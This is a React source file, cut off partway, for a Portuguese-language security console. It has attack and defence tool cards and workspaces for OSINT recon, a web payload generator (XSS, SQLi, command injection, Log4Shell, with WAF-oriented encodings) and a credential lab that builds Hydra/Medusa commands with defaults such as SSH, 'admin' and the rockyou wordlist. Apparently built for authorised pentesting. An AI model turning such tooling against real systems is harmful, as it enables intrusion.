"use client";

import React, { useCallback, useEffect, useState } from "react";
import {
  AlertTriangle,
  BookOpen,
  Bug,
  Check,
  CheckCircle2,
  Copy,
  Crosshair,
  Fingerprint,
  Flame,
  Globe2,
  Hash,
  KeyRound,
  Loader2,
  Lock,
  Play,
  RadioTower,
  RefreshCw,
  Shield,
  ShieldAlert,
  ShieldCheck,
  Skull,
  Sword,
  Wifi,
} from "lucide-react";

import {
  analyzeDdosTool,
  analyzeFirewallTool,
  analyzeForensicsTool,
  analyzeMalwareTool,
  analyzePasswordTool,
  analyzeWifiTool,
  buildCredentialCommands,
  buildWirelessPlan,
  type AssetResponse,
  type AttackFinding,
  type AttackSummary,
  type CredentialCommandResponse,
  type DdosAnalyzeResponse,
  type DdosPostureConfig,
  type DosLabLimitsResponse,
  type DosLabResponse,
  fetchDosLabLimits,
  fetchHostWifiBridgeScan,
  fetchPentestPlan,
  type FirewallAnalyzeResponse,
  type ForensicsAnalyzeResponse,
  generatePasswordTool,
  generateWebPayloads,
  generateWordlistTool,
  type HashIdentifyResponse,
  identifyHashTool,
  type MalwareAnalyzeResponse,
  type OsintReconResponse,
  type PasswordAnalyzeResponse,
  type PasswordGenerateResponse,
  type PentestPlanResponse,
  runDosLab,
  runOsintRecon,
  scanLocalWifiTool,
  type WebPayloadResponse,
  type WifiAnalyzeResponse,
  type WifiNetworkInput,
  type WirelessPlanResponse,
  type WordlistResponse,
} from "@/lib/api";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { NetworkToolsWorkspace } from "@/components/network-tools-workspace";

type SecurityToolId =
  | "network"
  | "osint"
  | "weblab"
  | "credentials"
  | "wirelesslab"
  | "doslab"
  | "pentest"
  | "password"
  | "forensics"
  | "firewall"
  | "malware"
  | "wifi"
  | "ddos";

type ToolCategory = "DEFENSE" | "ATTACK";

interface ToolCardSpec {
  id: SecurityToolId;
  category: ToolCategory;
  title: string;
  subtitle: string;
  badge?: string;
  iconBg: string;
  iconColor: string;
  borderActive: string;
  Icon: React.ComponentType<{ className?: string }>;
}

const CATEGORY_META: Record<
  ToolCategory,
  {
    title: string;
    subtitle: string;
    Icon: React.ComponentType<{ className?: string }>;
    accent: string;
    iconColor: string;
  }
> = {
  DEFENSE: {
    title: "Defesas",
    subtitle: "Monitoramento, hardening, resposta a incidentes e análise.",
    Icon: ShieldCheck,
    accent: "border-emerald-500/30 bg-emerald-500/5",
    iconColor: "text-emerald-400",
  },
  ATTACK: {
    title: "Ataques",
    subtitle: "Reconhecimento, validação ofensiva e exploração autorizada.",
    Icon: Sword,
    accent: "border-red-500/30 bg-red-500/5",
    iconColor: "text-red-400",
  },
};

const TOOL_CARDS: ToolCardSpec[] = [
  {
    id: "network",
    category: "ATTACK",
    title: "Nmap e TShark",
    subtitle: "Inventário, ataques controlados e capturas",
    iconBg: "bg-sky-500/15 border-sky-500/30",
    iconColor: "text-sky-500",
    borderActive: "border-sky-500/50 bg-sky-500/5",
    Icon: Crosshair,
  },
  {
    id: "osint",
    category: "ATTACK",
    title: "OSINT & Recon",
    subtitle: "DNS, HTTP, RDAP e Certificate Transparency",
    iconBg: "bg-cyan-500/15 border-cyan-500/30",
    iconColor: "text-cyan-400",
    borderActive: "border-cyan-500/50 bg-cyan-500/5",
    Icon: Globe2,
  },
  {
    id: "weblab",
    category: "ATTACK",
    title: "Web Payload Lab",
    subtitle: "Payloads de teste e comandos cURL",
    iconBg: "bg-orange-500/15 border-orange-500/30",
    iconColor: "text-orange-400",
    borderActive: "border-orange-500/50 bg-orange-500/5",
    Icon: Bug,
  },
  {
    id: "credentials",
    category: "ATTACK",
    title: "Credential Lab",
    subtitle: "Hashes, wordlists e Hydra/Medusa",
    iconBg: "bg-fuchsia-500/15 border-fuchsia-500/30",
    iconColor: "text-fuchsia-400",
    borderActive: "border-fuchsia-500/50 bg-fuchsia-500/5",
    Icon: Hash,
  },
  {
    id: "wirelesslab",
    category: "ATTACK",
    title: "Wireless Lab",
    subtitle: "Plano de ataque wireless autorizado",
    iconBg: "bg-indigo-500/15 border-indigo-500/30",
    iconColor: "text-indigo-400",
    borderActive: "border-indigo-500/50 bg-indigo-500/5",
    Icon: RadioTower,
  },
  {
    id: "doslab",
    category: "ATTACK",
    title: "DoS Resilience Lab",
    subtitle: "Stress test HTTP limitado em LAB",
    badge: "LAB",
    iconBg: "bg-red-500/15 border-red-500/30",
    iconColor: "text-red-400",
    borderActive: "border-red-500/50 bg-red-500/5",
    Icon: Flame,
  },
  {
    id: "pentest",
    category: "ATTACK",
    title: "Pentest Assistant",
    subtitle: "Testes de penetração guiados",
    badge: "PRO",
    iconBg: "bg-red-500/15 border-red-500/30",
    iconColor: "text-red-400",
    borderActive: "border-red-500/50 bg-red-500/5",
    Icon: Shield,
  },
  {
    id: "password",
    category: "DEFENSE",
    title: "Password Tools",
    subtitle: "Geração e análise de senhas",
    iconBg: "bg-amber-500/15 border-amber-500/30",
    iconColor: "text-amber-400",
    borderActive: "border-amber-500/50 bg-amber-500/5",
    Icon: KeyRound,
  },
  {
    id: "forensics",
    category: "DEFENSE",
    title: "Forensics",
    subtitle: "Análise forense digital",
    iconBg: "bg-pink-500/15 border-pink-500/30",
    iconColor: "text-pink-400",
    borderActive: "border-pink-500/50 bg-pink-500/5",
    Icon: Fingerprint,
  },
  {
    id: "firewall",
    category: "DEFENSE",
    title: "Firewall Tester",
    subtitle: "Teste regras de firewall",
    iconBg: "bg-yellow-500/15 border-yellow-500/30",
    iconColor: "text-yellow-400",
    borderActive: "border-yellow-500/50 bg-yellow-500/5",
    Icon: ShieldAlert,
  },
  {
    id: "malware",
    category: "DEFENSE",
    title: "Malware Analysis",
    subtitle: "Análise de malwares e payloads",
    iconBg: "bg-rose-500/15 border-rose-500/30",
    iconColor: "text-rose-400",
    borderActive: "border-rose-500/50 bg-rose-500/5",
    Icon: Skull,
  },
  {
    id: "wifi",
    category: "DEFENSE",
    title: "WiFi Auditor",
    subtitle: "Auditoria de redes sem fio",
    iconBg: "bg-sky-500/15 border-sky-500/30",
    iconColor: "text-sky-400",
    borderActive: "border-sky-500/50 bg-sky-500/5",
    Icon: Wifi,
  },
  {
    id: "ddos",
    category: "DEFENSE",
    title: "DDoS Analyzer",
    subtitle: "Análise e mitigação de DDoS",
    iconBg: "bg-orange-500/15 border-orange-500/30",
    iconColor: "text-orange-400",
    borderActive: "border-orange-500/50 bg-orange-500/5",
    Icon: Crosshair,
  },
];

interface ToolboxFamily {
  label: string;
  tools: string[];
}

const TOOLBOX_CATALOG: Record<
  ToolCategory,
  { label: string; description: string; families: ToolboxFamily[] }
> = {
  DEFENSE: {
    label: "Referências de defesa",
    description: "Detecção, resposta, hardening e análise forense.",
    families: [
      { label: "IDS/IPS & NSM", tools: ["Suricata", "Snort", "Zeek", "Wazuh"] },
      { label: "Firewall & Hardening", tools: ["nftables", "UFW", "Lynis", "OpenSCAP"] },
      { label: "Malware & Forense", tools: ["ClamAV", "YARA", "Volatility", "Autopsy"] },
      { label: "Threat Intel & Resposta", tools: ["MISP", "TheHive", "Velociraptor", "Sigma"] },
    ],
  },
  ATTACK: {
    label: "Referências de ataque",
    description: "Reconhecimento, exploração e validação ofensiva autorizada.",
    families: [
      { label: "Recon & OSINT", tools: ["Nmap", "Masscan", "Amass", "theHarvester"] },
      { label: "Web & API", tools: ["Burp Suite", "sqlmap", "Nikto", "ffuf", "Nuclei"] },
      { label: "Credenciais", tools: ["Hydra", "Medusa", "John the Ripper", "Hashcat"] },
      { label: "Wireless & Exploração", tools: ["Aircrack-ng", "Bettercap", "Metasploit", "SearchSploit"] },
    ],
  },
};

const DISTRO_INSPIRATIONS = [
  { name: "Kali Linux", note: "Recon, exploração, wireless e forense." },
  { name: "Parrot OS", note: "Pentest, privacidade e defesa." },
  { name: "BlackArch", note: "Catálogo avançado com milhares de ferramentas." },
  { name: "BackBox", note: "Avaliação de segurança e testes de intrusão." },
];

function severityBadgeVariant(
  severity: string
): "critical" | "warning" | "default" | "outline" | "success" {
  switch (severity) {
    case "CRITICAL":
      return "critical";
    case "HIGH":
      return "warning";
    case "MEDIUM":
      return "default";
    case "LOW":
    case "INFO":
      return "outline";
    default:
      return "outline";
  }
}

function CopyTextButton({ value, label = "Copiar" }: { value: string; label?: string }) {
  const [copied, setCopied] = useState(false);
  return (
    <Button
      type="button"
      size="sm"
      variant="outline"
      onClick={() => {
        if (typeof navigator !== "undefined" && navigator.clipboard) {
          void navigator.clipboard.writeText(value);
          setCopied(true);
          setTimeout(() => setCopied(false), 1800);
        }
      }}
    >
      {copied ? (
        <>
          <Check className="h-3.5 w-3.5 mr-1 text-emerald-400" />
          Copiado
        </>
      ) : (
        <>
          <Copy className="h-3.5 w-3.5 mr-1" />
          {label}
        </>
      )}
    </Button>
  );
}

function ToolFindingsList({
  findings,
  summary,
  title = "Achados",
}: {
  findings: AttackFinding[];
  summary: AttackSummary;
  title?: string;
}) {
  return (
    <section aria-label={title} className="space-y-3">
      <div className="flex flex-wrap items-center gap-2">
        <ShieldAlert className="h-4 w-4 text-red-400" />
        <h4 className="text-sm font-semibold">{title}</h4>
        <Badge variant={summary.risk_level === "NONE" ? "success" : "critical"}>
          Risco {summary.risk_level}
        </Badge>
        {Object.entries(summary.by_severity)
          .filter(([, count]) => count > 0)
          .map(([severity, count]) => (
            <Badge key={severity} variant={severityBadgeVariant(severity)}>
              {severity}: {count}
            </Badge>
          ))}
      </div>
      {findings.length === 0 ? (
        <p className="text-xs text-slate-500">
          Nenhum achado automático. Correlacione com logs e validação manual.
        </p>
      ) : (
        <div className="space-y-2">
          {findings.map((finding) => (
            <article
              key={finding.finding_id}
              className="rounded-md border border-slate-200 dark:border-slate-800 p-3 space-y-1.5"
            >
              <div className="flex flex-wrap items-center gap-1.5">
                <Badge variant={severityBadgeVariant(finding.severity)}>
                  {finding.severity}
                </Badge>
                <Badge variant="outline">{finding.category}</Badge>
                {finding.mitre_attack && (
                  <Badge variant="outline">MITRE {finding.mitre_attack}</Badge>
                )}
                {finding.cwe_id && <Badge variant="outline">{finding.cwe_id}</Badge>}
              </div>
              <p className="text-sm font-semibold">{finding.title}</p>
              <p className="text-xs text-slate-600 dark:text-slate-300">
                {finding.description}
              </p>
              <p className="break-all font-mono text-xs text-slate-500">
                {finding.evidence}
              </p>
              <p className="text-xs text-emerald-600 dark:text-emerald-400">
                <strong>Correção:</strong> {finding.remediation}
              </p>
            </article>
          ))}
        </div>
      )}
    </section>
  );
}

export interface SecurityToolsPanelProps {
  token: string | null;
  assets: AssetResponse[];
  onNavigateToScans?: () => void;
}

export function SecurityToolsPanel({
  token,
  assets,
  onNavigateToScans,
}: SecurityToolsPanelProps) {
  const [activeTool, setActiveTool] = useState<SecurityToolId>("pentest");

  return (
    <div className="space-y-6">
      {/* Launcher Hub estilo SOC inspirado no catálogo de ferramentas */}
      <Card>
        <CardHeader className="pb-3">
          <div className="flex flex-wrap items-center justify-between gap-3">
            <div className="flex items-center gap-2">
              <Shield className="h-4 w-4 text-red-400" />
              <CardTitle className="text-xs font-bold tracking-wider uppercase text-slate-500 dark:text-slate-400">
                SEGURANÇA &amp; FERRAMENTAS SOC
              </CardTitle>
            </div>
            <Badge variant="outline">
              <Lock className="h-3 w-3 mr-1" />
              Defesa + Ataque Autorizado · Zero Ataques Destrutivos
            </Badge>
          </div>
        </CardHeader>
        <CardContent className="space-y-6">
          {(["DEFENSE", "ATTACK"] as ToolCategory[]).map((category) => {
            const meta = CATEGORY_META[category];
            const Icon = meta.Icon;
            const cards = TOOL_CARDS.filter((card) => card.category === category);
            return (
              <section key={category} aria-label={meta.title} className="space-y-3">
                <div className={`rounded-lg border p-3 ${meta.accent}`}>
                  <div className="flex flex-wrap items-center gap-2">
                    <Icon className={`h-4 w-4 ${meta.iconColor}`} />
                    <h3 className="text-sm font-bold uppercase tracking-wider">
                      {meta.title}
                    </h3>
                    <Badge variant="outline">{cards.length} ferramentas</Badge>
                  </div>
                  <p className="mt-1 text-xs text-slate-500 dark:text-slate-400">
                    {meta.subtitle}
                  </p>
                </div>
                <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-3">
                  {cards.map((card) => {
                    const isSelected = activeTool === card.id;
                    const CardIcon = card.Icon;
                    return (
                      <button
                        key={card.id}
                        type="button"
                        onClick={() => setActiveTool(card.id)}
                        aria-pressed={isSelected}
                        className={`group text-left flex items-center gap-4 p-3.5 rounded-lg border transition-all ${
                          isSelected
                            ? `${card.borderActive} ring-1 ring-inset ring-slate-400/20`
                            : "border-slate-200 dark:border-slate-800 bg-slate-50/60 dark:bg-slate-900/50 hover:bg-slate-100 dark:hover:bg-slate-800/70"
                        }`}
                      >
                        <div
                          className={`h-11 w-11 rounded-lg border flex items-center justify-center shrink-0 ${card.iconBg}`}
                        >
                          <CardIcon className={`h-5 w-5 ${card.iconColor}`} />
                        </div>
                        <div className="min-w-0 flex-1">
                          <div className="flex items-center gap-2">
                            <span className="font-semibold text-sm text-slate-900 dark:text-slate-100">
                              {card.title}
                            </span>
                            {card.badge && (
                              <span className="px-1.5 py-0.5 text-[10px] font-bold tracking-wide rounded bg-red-500/20 text-red-400 border border-red-500/30">
                                {card.badge}
                              </span>
                            )}
                          </div>
                          <p className="text-xs text-slate-500 dark:text-slate-400 truncate mt-0.5">
                            {card.subtitle}
                          </p>
                        </div>
                      </button>
                    );
                  })}
                </div>
              </section>
            );
          })}

          <section
            aria-label="Catálogo de ferramentas inspirado em distros de hacking"
            className="rounded-lg border border-slate-200 dark:border-slate-800 bg-slate-50/60 dark:bg-slate-900/40 p-4 space-y-4"
          >
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div className="flex items-center gap-2">
                <BookOpen className="h-4 w-4 text-violet-400" />
                <h3 className="text-sm font-bold">
                  Catálogo inspirado em distros de hacking
                </h3>
              </div>
              <div className="flex flex-wrap gap-1">
                <Badge variant="outline">Kali</Badge>
                <Badge variant="outline">Parrot</Badge>
                <Badge variant="outline">BlackArch</Badge>
                <Badge variant="outline">BackBox</Badge>
              </div>
            </div>
            <p className="text-xs text-slate-500 dark:text-slate-400">
              Referências de famílias de ferramentas usadas nessas distribuições. Os
              workspaces disponíveis neste console estão indicados acima em Defesas e
              Ataques; as demais referências servem como guia de capacidades.
            </p>
            <div className="grid grid-cols-1 xl:grid-cols-2 gap-4">
              {(["DEFENSE", "ATTACK"] as ToolCategory[]).map((category) => {
                const catalog = TOOLBOX_CATALOG[category];
                return (
                  <div key={category} className="space-y-2">
                    <div>
                      <p className="text-xs font-semibold uppercase tracking-wide">
                        {catalog.label}
                      </p>
                      <p className="text-[11px] text-slate-500 dark:text-slate-400">
                        {catalog.description}
                      </p>
                    </div>
                    <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
                      {catalog.families.map((family) => (
                        <div
                          key={family.label}
                          className="rounded-md border border-slate-200 dark:border-slate-800 p-2 space-y-1.5"
                        >
                          <p className="text-[11px] font-semibold">{family.label}</p>
                          <div className="flex flex-wrap gap-1">
                            {family.tools.map((tool) => (
                              <Badge key={tool} variant="outline">
                                {tool}
                              </Badge>
                            ))}
                          </div>
                        </div>
                      ))}
                    </div>
                  </div>
                );
              })}
            </div>
            <div className="grid grid-cols-1 sm:grid-cols-2 xl:grid-cols-4 gap-2">
              {DISTRO_INSPIRATIONS.map((distro) => (
                <div
                  key={distro.name}
                  className="rounded-md border border-slate-200 dark:border-slate-800 p-2"
                >
                  <div className="flex items-center gap-1.5">
                    <Globe2 className="h-3.5 w-3.5 text-sky-400" />
                    <p className="text-xs font-semibold">{distro.name}</p>
                  </div>
                  <p className="text-[11px] text-slate-500 dark:text-slate-400 mt-1">
                    {distro.note}
                  </p>
                </div>
              ))}
            </div>
          </section>
        </CardContent>
      </Card>

      {/* Área de Trabalho da Ferramenta Selecionada */}
      {activeTool === "network" && <NetworkToolsWorkspace token={token} assets={assets} />}
      {activeTool === "osint" && <OsintReconWorkspace token={token} />}
      {activeTool === "weblab" && <WebPayloadWorkspace token={token} />}
      {activeTool === "credentials" && <CredentialLabWorkspace token={token} />}
      {activeTool === "wirelesslab" && <WirelessLabWorkspace token={token} />}
      {activeTool === "doslab" && <DosLabWorkspace token={token} assets={assets} />}
      {activeTool === "pentest" && (
        <PentestAssistantWorkspace
          token={token}
          assets={assets}
          onNavigateToScans={onNavigateToScans}
        />
      )}
      {activeTool === "password" && <PasswordToolsWorkspace token={token} />}
      {activeTool === "forensics" && <ForensicsWorkspace token={token} />}
      {activeTool === "firewall" && <FirewallTesterWorkspace token={token} />}
      {activeTool === "malware" && <MalwareAnalysisWorkspace token={token} />}
      {activeTool === "wifi" && <WifiAuditorWorkspace token={token} />}
      {activeTool === "ddos" && (
        <DdosAnalyzerWorkspace token={token} assets={assets} />
      )}
    </div>
  );
}

// ---------------------------------------------------------------------------
// 1. OSINT & Recon
// ---------------------------------------------------------------------------

const toolFieldClass =
  "w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5 text-xs";

function OsintReconWorkspace({ token }: { token: string | null }) {
  const [target, setTarget] = useState("");
  const [includeRdap, setIncludeRdap] = useState(true);
  const [includeCt, setIncludeCt] = useState(true);
  const [result, setResult] = useState<OsintReconResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleRun(event: React.FormEvent) {
    event.preventDefault();
    if (!token || !target.trim()) return;
    setLoading(true);
    setError(null);
    try {
      setResult(
        await runOsintRecon(token, {
          target: target.trim(),
          include_rdap: includeRdap,
          include_certificate_transparency: includeCt,
        })
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : "Falha no reconhecimento OSINT.");
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <CardTitle className="flex items-center gap-2 text-base">
          <Globe2 className="h-5 w-5 text-cyan-400" />
          OSINT &amp; Recon · DNS, HTTP, RDAP e Certificate Transparency
        </CardTitle>
        <p className="text-xs text-slate-500 dark:text-slate-400">
          Reconhecimento passivo de superfície externa. Nenhum payload é enviado ao alvo.
        </p>
      </CardHeader>
      <CardContent className="space-y-4">
        <form className="grid gap-3" onSubmit={handleRun}>
          <label className="grid gap-1 text-xs font-medium">
            Domínio ou URL
            <input
              className={toolFieldClass}
              value={target}
              onChange={(event) => setTarget(event.target.value)}
              placeholder="https://exemplo.com"
              required
            />
          </label>
          <div className="flex flex-wrap gap-4 text-xs">
            <label className="flex items-center gap-2">
              <input
                type="checkbox"
                checked={includeRdap}
                onChange={(event) => setIncludeRdap(event.target.checked)}
              />
              Consultar RDAP
            </label>
            <label className="flex items-center gap-2">
              <input
                type="checkbox"
                checked={includeCt}
                onChange={(event) => setIncludeCt(event.target.checked)}
              />
              Certificate Transparency
            </label>
          </div>
          <Button type="submit" disabled={!token || !target.trim() || loading}>
            {loading ? (
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
            ) : (
              <Play className="h-4 w-4 mr-2" />
            )}
            Executar reconhecimento
          </Button>
        </form>

        {error && (
          <p role="alert" className="text-xs text-red-400">
            {error}
          </p>
        )}

        {result && (
          <div className="space-y-4 border-t border-slate-200 dark:border-slate-800 pt-4">
            <div className="flex flex-wrap gap-1.5 text-xs">
              <Badge variant="outline">{result.hostname}</Badge>
              <Badge variant="outline">{result.resolved_ips.length} IP(s)</Badge>
              <Badge variant="outline">
                HTTP {result.http.status_code ?? "—"}
              </Badge>
              <Badge variant={result.http.tls_verified ? "success" : "critical"}>
                TLS {result.http.tls_verified ? "validado" : "não validado"}
              </Badge>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 gap-3 text-xs">
              <div className="rounded-md border border-slate-200 dark:border-slate-800 p-3 space-y-1">
                <p className="font-semibold">DNS</p>
                <p><strong>A:</strong> {result.dns.a.join(", ") || "—"}</p>
                <p><strong>AAAA:</strong> {result.dns.aaaa.join(", ") || "—"}</p>
                <p><strong>MX:</strong> {result.dns.mx.join(", ") || "—"}</p>
                <p><strong>NS:</strong> {result.dns.ns.join(", ") || "—"}</p>
                <p><strong>SPF:</strong> {result.dns.spf || "ausente"}</p>
                <p><strong>DMARC:</strong> {result.dns.dmarc || "ausente"}</p>
              </div>
              <div className="rounded-md border border-slate-200 dark:border-slate-800 p-3 space-y-1">
                <p className="font-semibold">HTTP</p>
                <p><strong>URL final:</strong> {result.http.final_url || "—"}</p>
                <p><strong>Servidor:</strong> {result.http.server || "—"}</p>
                <p><strong>Powered by:</strong> {result.http.powered_by || "—"}</p>
                <p><strong>Título:</strong> {result.http.title || "—"}</p>
                <p><strong>robots.txt:</strong> {result.http.robots_txt ? "encontrado" : "não"}</p>
                <p><strong>security.txt:</strong> {result.http.security_txt ? "encontrado" : "não"}</p>
              </div>
            </div>

            {result.http.technologies.length > 0 && (
              <div className="flex flex-wrap gap-1">
                {result.http.technologies.map((tech) => (
                  <Badge key={tech} variant="outline">{tech}</Badge>
                ))}
              </div>
            )}

            {result.rdap && (
              <div className="rounded-md border border-slate-200 dark:border-slate-800 p-3 text-xs space-y-1">
                <p className="font-semibold">RDAP</p>
                <p><strong>Registrar:</strong> {result.rdap.registrar || "—"}</p>
                <p><strong>Status:</strong> {result.rdap.statuses.join(", ") || "—"}</p>
                <p><strong>Nameservers:</strong> {result.rdap.nameservers.join(", ") || "—"}</p>
                {Object.entries(result.rdap.events).map(([event, date]) => (
                  <p key={event}><strong>{event}:</strong> {date}</p>
                ))}
              </div>
            )}

            {result.certificate_transparency && (
              <div className="rounded-md border border-slate-200 dark:border-slate-800 p-3 text-xs space-y-2">
                <p className="font-semibold">
                  Certificate Transparency · {result.certificate_transparency.count} nome(s)
                </p>
                <div className="flex flex-wrap gap-1">
                  {result.certificate_transparency.names.slice(0, 30).map((name) => (
                    <Badge key={name} variant="outline">{name}</Badge>
                  ))}
                </div>
              </div>
            )}

            <ToolFindingsList
              findings={result.findings}
              summary={result.summary}
              title="Achados de reconhecimento"
            />
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 1. Web Payload Lab
// ---------------------------------------------------------------------------

function WebPayloadWorkspace({ token }: { token: string | null }) {
  const [category, setCategory] = useState("ALL");
  const [encoding, setEncoding] = useState("RAW");
  const [targetUrl, setTargetUrl] = useState("");
  const [method, setMethod] = useState("GET");
  const [parameter, setParameter] = useState("q");
  const [result, setResult] = useState<WebPayloadResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleGenerate(event: React.FormEvent) {
    event.preventDefault();
    if (!token) return;
    setLoading(true);
    setError(null);
    try {
      setResult(
        await generateWebPayloads(token, {
          category,
          encoding,
          target_url: targetUrl.trim() || undefined,
          method,
          parameter: parameter.trim() || "q",
        })
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : "Falha ao gerar payloads.");
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <CardTitle className="flex items-center gap-2 text-base">
          <Bug className="h-5 w-5 text-orange-400" />
          Web Payload Lab · XSS, SQLi, LFI, SSRF, XXE, SSTI e Log4Shell
        </CardTitle>
        <p className="text-xs text-slate-500 dark:text-slate-400">
          Catálogo de payloads de teste com codificações e comando cURL sugerido. Nada
          é enviado automaticamente ao alvo.
        </p>
      </CardHeader>
      <CardContent className="space-y-4">
        <form className="grid gap-3" onSubmit={handleGenerate}>
          <div className="grid grid-cols-1 md:grid-cols-3 gap-2">
            <label className="grid gap-1 text-xs font-medium">
              Categoria
              <select
                className={toolFieldClass}
                value={category}
                onChange={(event) => setCategory(event.target.value)}
              >
                <option value="ALL">Todas</option>
                <option value="XSS">XSS</option>
                <option value="SQLI">SQL Injection</option>
                <option value="LFI">LFI / Path Traversal</option>
                <option value="CMDI">Command Injection</option>
                <option value="SSRF">SSRF</option>
                <option value="XXE">XXE</option>
                <option value="SSTI">SSTI</option>
                <option value="LOG4SHELL">Log4Shell</option>
                <option value="OPEN_REDIRECT">Open Redirect</option>
              </select>
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Codificação
              <select
                className={toolFieldClass}
                value={encoding}
                onChange={(event) => setEncoding(event.target.value)}
              >
                <option value="RAW">RAW</option>
                <option value="URL">URL encode</option>
                <option value="DOUBLE_URL">Double URL encode</option>
                <option value="HTML_ENTITY">Entidade HTML</option>
                <option value="BASE64">Base64</option>
                <option value="HEX">Hex</option>
                <option value="UNICODE">Unicode</option>
              </select>
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Método
              <select
                className={toolFieldClass}
                value={method}
                onChange={(event) => setMethod(event.target.value)}
              >
                <option value="GET">GET</option>
                <option value="POST">POST</option>
                <option value="PUT">PUT</option>
                <option value="PATCH">PATCH</option>
              </select>
            </label>
          </div>
          <div className="grid grid-cols-1 md:grid-cols-2 gap-2">
            <label className="grid gap-1 text-xs font-medium">
              URL de laboratório (opcional)
              <input
                className={toolFieldClass}
                value={targetUrl}
                onChange={(event) => setTargetUrl(event.target.value)}
                placeholder="https://lab-target/api/search"
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Parâmetro
              <input
                className={toolFieldClass}
                value={parameter}
                onChange={(event) => setParameter(event.target.value)}
                placeholder="q"
              />
            </label>
          </div>
          <Button type="submit" disabled={!token || loading}>
            {loading ? (
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
            ) : (
              <Play className="h-4 w-4 mr-2" />
            )}
            Gerar payloads
          </Button>
        </form>

        {error && <p role="alert" className="text-xs text-red-400">{error}</p>}

        {result && (
          <div className="space-y-3 border-t border-slate-200 dark:border-slate-800 pt-4">
            {result.curl_command && (
              <div className="space-y-1">
                <div className="flex items-center justify-between">
                  <p className="text-xs font-semibold">Comando cURL sugerido</p>
                  <CopyTextButton value={result.curl_command} />
                </div>
                <pre className="overflow-x-auto rounded bg-slate-950 p-2 text-[11px] text-slate-200">
                  {result.curl_command}
                </pre>
              </div>
            )}
            <div className="space-y-2">
              {result.payloads.map((item) => (
                <div
                  key={item.payload_id}
                  className="rounded-md border border-slate-200 dark:border-slate-800 p-3 space-y-1.5 text-xs"
                >
                  <div className="flex flex-wrap items-center gap-1.5">
                    <Badge variant="outline">{item.payload_id}</Badge>
                    <Badge variant="default">{item.category}</Badge>
                    <span className="font-semibold">{item.name}</span>
                  </div>
                  <p className="break-all font-mono text-[11px]">{item.payload}</p>
                  {item.encoded !== item.payload && (
                    <div className="flex items-start gap-2">
                      <p className="break-all font-mono text-[11px] text-cyan-400">
                        {item.encoded}
                      </p>
                      <CopyTextButton value={item.encoded} label="Copiar codificado" />
                    </div>
                  )}
                  <p><strong>Detecção:</strong> {item.detection}</p>
                  <p><strong>Impacto:</strong> {item.impact}</p>
                  <p className="text-emerald-400"><strong>Correção:</strong> {item.remediation}</p>
                  <p className="text-slate-500"><strong>WAF:</strong> {item.waf_notes}</p>
                </div>
              ))}
            </div>
            <ul className="list-disc pl-5 text-xs text-amber-300 space-y-1">
              {result.safety_notes.map((note) => (
                <li key={note}>{note}</li>
              ))}
            </ul>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 1. Credential Lab
// ---------------------------------------------------------------------------

function CredentialLabWorkspace({ token }: { token: string | null }) {
  const [mode, setMode] = useState<"hash" | "wordlist" | "command">("hash");
  const [hashValue, setHashValue] = useState("");
  const [hashResult, setHashResult] = useState<HashIdentifyResponse | null>(null);
  const [baseWords, setBaseWords] = useState("empresa, projeto, lab");
  const [includeYears, setIncludeYears] = useState(true);
  const [includeSuffixes, setIncludeSuffixes] = useState(true);
  const [leetspeak, setLeetspeak] = useState(true);
  const [maxResults, setMaxResults] = useState(100);
  const [wordlistResult, setWordlistResult] = useState<WordlistResponse | null>(null);
  const [targetHost, setTargetHost] = useState("lab-target");
  const [service, setService] = useState("ssh");
  const [username, setUsername] = useState("admin");
  const [wordlistPath, setWordlistPath] = useState("/usr/share/wordlists/rockyou.txt");
  const [threads, setThreads] = useState(4);
  const [commandResult, setCommandResult] = useState<CredentialCommandResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function run(action: () => Promise<void>) {
    setLoading(true);
    setError(null);
    try {
      await action();
    } catch (err) {
      setError(err instanceof Error ? err.message : "Falha na ferramenta de credenciais.");
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <CardTitle className="flex items-center gap-2 text-base">
          <Hash className="h-5 w-5 text-fuchsia-400" />
          Credential Lab · Hashes, Wordlists e Hydra/Medusa
        </CardTitle>
        <p className="text-xs text-slate-500 dark:text-slate-400">
          Identificação de hashes, geração de candidatos e construção de comandos.
          Nenhum hash é quebrado e nenhum comando é executado pelo backend.
        </p>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="flex flex-wrap gap-2">
          <Button
            type="button"
            size="sm"
            variant={mode === "hash" ? "default" : "outline"}
            onClick={() => setMode("hash")}
          >
            Identificar hash
          </Button>
          <Button
            type="button"
            size="sm"
            variant={mode === "wordlist" ? "default" : "outline"}
            onClick={() => setMode("wordlist")}
          >
            Gerar wordlist
          </Button>
          <Button
            type="button"
            size="sm"
            variant={mode === "command" ? "default" : "outline"}
            onClick={() => setMode("command")}
          >
            Comandos Hydra/Medusa
          </Button>
        </div>

        {error && <p role="alert" className="text-xs text-red-400">{error}</p>}

        {mode === "hash" && (
          <div className="space-y-3">
            <label className="grid gap-1 text-xs font-medium">
              Hash ou blob de autenticação
              <input
                className={toolFieldClass}
                value={hashValue}
                onChange={(event) => setHashValue(event.target.value)}
                placeholder="5d41402abc4b2a76b9719d911017c592"
              />
            </label>
            <Button
              type="button"
              disabled={!token || !hashValue.trim() || loading}
